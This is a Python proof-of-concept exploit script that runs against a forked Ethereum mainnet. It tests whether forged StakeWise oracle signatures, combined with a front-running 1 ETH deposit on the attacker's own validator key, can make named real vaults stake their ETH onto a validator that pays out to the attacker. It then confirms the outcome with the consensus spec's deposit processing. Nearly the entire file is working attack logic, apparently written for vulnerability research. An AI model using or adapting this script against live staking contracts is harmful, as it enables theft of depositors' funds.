# Can six forged StakeWise oracle keys send a vault's unstaked ETH to a validator that pays somebody else?
import sys; sys.path.insert(0,'/tmp/cspec/tests/core/pyspec')
from lib import *
from eth_abi import encode
from eth_keys import keys as EK
from eth_consensus_specs.fulu import mainnet as S
from eth_consensus_specs.utils import bls
KP='0x6b5815467da09daa7dc83db21c9239d98bb487b5'; DC='0x00000000219ab540356cbb839cbe05303d7705fa'; ST='0x'+'22'*20; b32=lambda x:bytes.fromhex(x[2:])
k_=lambda b:keccak(b) if isinstance(b,bytes) else keccak(b.encode()); G=10**9
AC=b'\1'+bytes(11)+bytes.fromhex(ATT[2:])
def newkey(i):
    sk=1000+i; pk=S.BLSPubkey(bls.SkToPk(sk)); m=S.DepositMessage(pubkey=pk,withdrawal_credentials=S.Bytes32(AC),amount=S.Gwei(G)); r=S.compute_signing_root(m,S.compute_domain(S.DOMAIN_DEPOSIT)); return pk,bls.Sign(sk,r)
def droot(pk,cr,amt,sig): return bytes(S.hash_tree_root(S.DepositData(pubkey=pk,withdrawal_credentials=S.Bytes32(cr),amount=S.Gwei(amt),signature=S.BLSSignature(sig))))
f=Fork(BLK,8677); EV=[]
def note(r):
    for l in r.get('logs',[]):
        if l['address'].lower()==DC:
            d=bytes.fromhex(l['data'][2:]); g=lambda o,n:d[o:o+n]; q=[int.from_bytes(d[32*i:32*i+32],'big') for i in range(5)]
            EV.append(dict(pubkey=d[q[0]+32:q[0]+80],withdrawal_credentials=d[q[1]+32:q[1]+64],amount=int.from_bytes(d[q[2]+32:q[2]+40],'little'),signature=d[q[3]+32:q[3]+128]))
try:
    ks=sorted([EK.PrivateKey(k_(b'oracle%d'%i)) for i in range(6)],key=lambda k:int(k.public_key.to_address(),16)); ow='0x'+f.sc(KP,'owner()')[-40:]
    for k in ks: x=f.tx(ow,KP,cd('addOracle(address)',(k.public_key.to_address(),))); assert x['ok'],why(x)
    print('oracles needed to approve a validator:',int(f.sc(KP,'validatorsMinOracles()'),16),'of',int(f.sc(KP,'totalOracles()'),16)-6,'; six test keys made oracles, in place of six forged ones')
    dom=k_(encode(['bytes32','bytes32','bytes32','uint256','address'],[k_('EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)'),k_('KeeperOracles'),k_('1'),1,KP])); TH=k_('KeeperValidators(bytes32 validatorsRegistryRoot,address vault,bytes validators,string exitSignaturesIpfsHash,uint256 deadline)')
    root=lambda:b32(f.sc(DC,'get_deposit_root()')); dl=int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16)+86400
    def appr(v,vals,n=6,rt=None):
        rt=rt or root(); h=k_(b'\x19\x01'+dom+k_(encode(['bytes32','bytes32','address','bytes32','bytes32','uint256'],[TH,rt,v,k_(vals),k_('x'),dl]))); s=b''.join(x.r.to_bytes(32,'big')+x.s.to_bytes(32,'big')+bytes([x.v+27]) for x in (k.sign_msg_hash(h) for k in ks[:n])); return (rt,dl,vals,s,'x')
    P='(bytes32,uint256,bytes,bytes,string)'; wd=lambda v:int(f.sc(v,'withdrawableAssets()'),16)
    def pre(i):
        pk,sg=newkey(i); x=f.tx(ATT,DC,cd('deposit(bytes,bytes,bytes,bytes32)',(bytes(pk),AC,bytes(sg),droot(pk,AC,G,sg))),value=10**18); assert x['ok'],why(x); note(x); return pk
    def v5(v,i,amt):
        mg='0x'+f.sc(v,'validatorsManager()')[-40:]; print('vault',v,'version',int(f.sc(v,'version()'),16),'manager',mg,'a plain account' if len(f.rpc('eth_getCode',[mg,'latest']))<4 else 'a contract','can stake',wd(v)/1e18,'ETH',flush=True)
        r0=root(); pk=pre(i); print('   the attacker puts 1 ETH on a new validator key, with his own withdrawal address'); cr=b'\2'+bytes(11)+b32(v); sg=bytes(96); vals=bytes(pk)+sg+droot(pk,cr,amt,sg)+amt.to_bytes(8,'big')
        go=lambda who,a:f.tx(who,v,cd('registerValidators('+P+',bytes)',(a,b'')),gas=3000000)
        for n,w_,a in [('approved before the attacker\'s deposit',mg,appr(v,vals,rt=r0)),('five oracles and the manager',mg,appr(v,vals,5)),('six oracles, not the manager',ST,appr(v,vals)),('six oracles and the manager',mg,appr(v,vals))]:
            x=go(w_,a); print('   the vault stakes on it,',n+':',x['ok'] or why(x),flush=True)
        note(x); print('   left to stake',wd(v)/1e18,'ETH')
        return pk
    K=[]
    v='0x4c09bc47db288f998b33cd63bcc1b6ddcce13f33'; K.append((v,v5(v,1,int(wd(v)//10**9))))
    v='0xac0f906e433d58fa868f936e8a43230473652885'; f.rpc('anvil_setBalance',[v,hex(int(f.rpc('eth_getBalance',[v,'latest']),16)+4000*10**18)]); print('4,000 ETH put on the next vault, as if its validators had sent it back'); K.append((v,v5(v,2,2048*G)))
    v='0x4fef9d741011476750a243ac70b9789a63dd47df'; km='0x'+f.sc(v,'keysManager()')[-40:]; t=int(f.sc(km,'getThreshold()'),16); O=OW(f,km); print('vault',v,'version 1, keys manager',km,'a Safe, %d of %d,'%(t,len(O)),'can stake',wd(v)/1e18,'ETH')
    pk=pre(3); cr=b'\1'+bytes(11)+b32(v); sg=bytes(96); vals=bytes(pk)+sg+droot(pk,cr,32*G,sg); N=int(wd(v)//(32*10**18))
    lf=lambda i:k_(k_(encode(['bytes','uint256'],[vals,i])))
    # a tree of 64 leaves, all the same key
    n=64; T=[lf(i) for i in range(n)]; lv=[T]; H=lambda a,b:k_(min(a,b)+max(a,b))
    while len(lv[-1])>1: q=lv[-1]; lv.append([H(q[i],q[i+1]) for i in range(0,len(q),2)])
    rt=lv[-1][0]; pf=lambda i:[lv[d][(i>>d)^1] for d in range(6)]
    go=lambda who,a,i:f.tx(who,v,cd('registerValidator('+P+',bytes32[])',(a,pf(i))),gas=3000000)
    x=go(ST,appr(v,vals),0); print('   six oracles, before the keys manager lists the key:',x['ok'] or why(x)); x=exe(f,km,v,cd('setValidatorsRoot(bytes32)',(rt,)),O[:t-1]); print('   one owner fewer sets the list:',x['ok'] or why(x)); x=exe(f,km,v,cd('setValidatorsRoot(bytes32)',(rt,)),O[:t]); print('   the keys manager lists it:',x['ok'] or why(x))
    x=go(ST,appr(v,vals,5),0); print('   five oracles:',x['ok'] or why(x))
    for i in range(3): x=go(ST,appr(v,vals),i); note(x); print('   six oracles, sent by a stranger, deposit',i+1,':',x['ok'] or why(x),'left to stake',wd(v)/1e18,flush=True)
    K.append((v,pk))
    # the beacon chain's part, by the consensus spec's own code (Fulu, live at that block), fed with the deposit contract's logs in their order
    st=S.BeaconState(); st.slot=S.Slot(64); st.finalized_checkpoint.epoch=S.Epoch(2)
    st.fork.current_version=S.config.FULU_FORK_VERSION
    for i in range(64):
        st.validators.append(S.Validator(pubkey=S.BLSPubkey(i.to_bytes(48,'big')),withdrawal_credentials=S.Bytes32(b'\2'+bytes(31)),effective_balance=S.Gwei(2048*G),activation_epoch=S.Epoch(0),activation_eligibility_epoch=S.Epoch(0),exit_epoch=S.FAR_FUTURE_EPOCH,withdrawable_epoch=S.FAR_FUTURE_EPOCH)); st.balances.append(S.Gwei(2048*G)); st.previous_epoch_participation.append(S.ParticipationFlags(0)); st.current_epoch_participation.append(S.ParticipationFlags(0)); st.inactivity_scores.append(S.Uint64(0))
    for e in EV: S.process_deposit_request(st,S.DepositRequest(pubkey=S.BLSPubkey(e['pubkey']),withdrawal_credentials=S.Bytes32(e['withdrawal_credentials']),amount=S.Gwei(e['amount']),signature=S.BLSSignature(e['signature']),index=S.Uint64(0)))
    print('consensus spec, fork',S.fork,':',len(EV),'deposits queued'); c=0
    while len(st.pending_deposits): S.process_pending_deposits(st); c+=1; assert c<200
    S.process_effective_balance_updates(st)
    pks=[bytes(x.pubkey) for x in st.validators]
    for v,pk in K:
        i=pks.index(bytes(pk)); q=st.validators[i]; print('   key funded by vault',v,': withdrawal address 0x'+bytes(q.withdrawal_credentials)[12:].hex(),'(the attacker)' if bytes(q.withdrawal_credentials)==AC else '(NOT the attacker)','balance',int(st.balances[i])/1e9,'ETH; paid out without an exit once active:',S.is_partially_withdrawable_validator(q,st.balances[i]),(int(st.balances[i])-32*G)/1e9)
finally: print('END'); f.close()
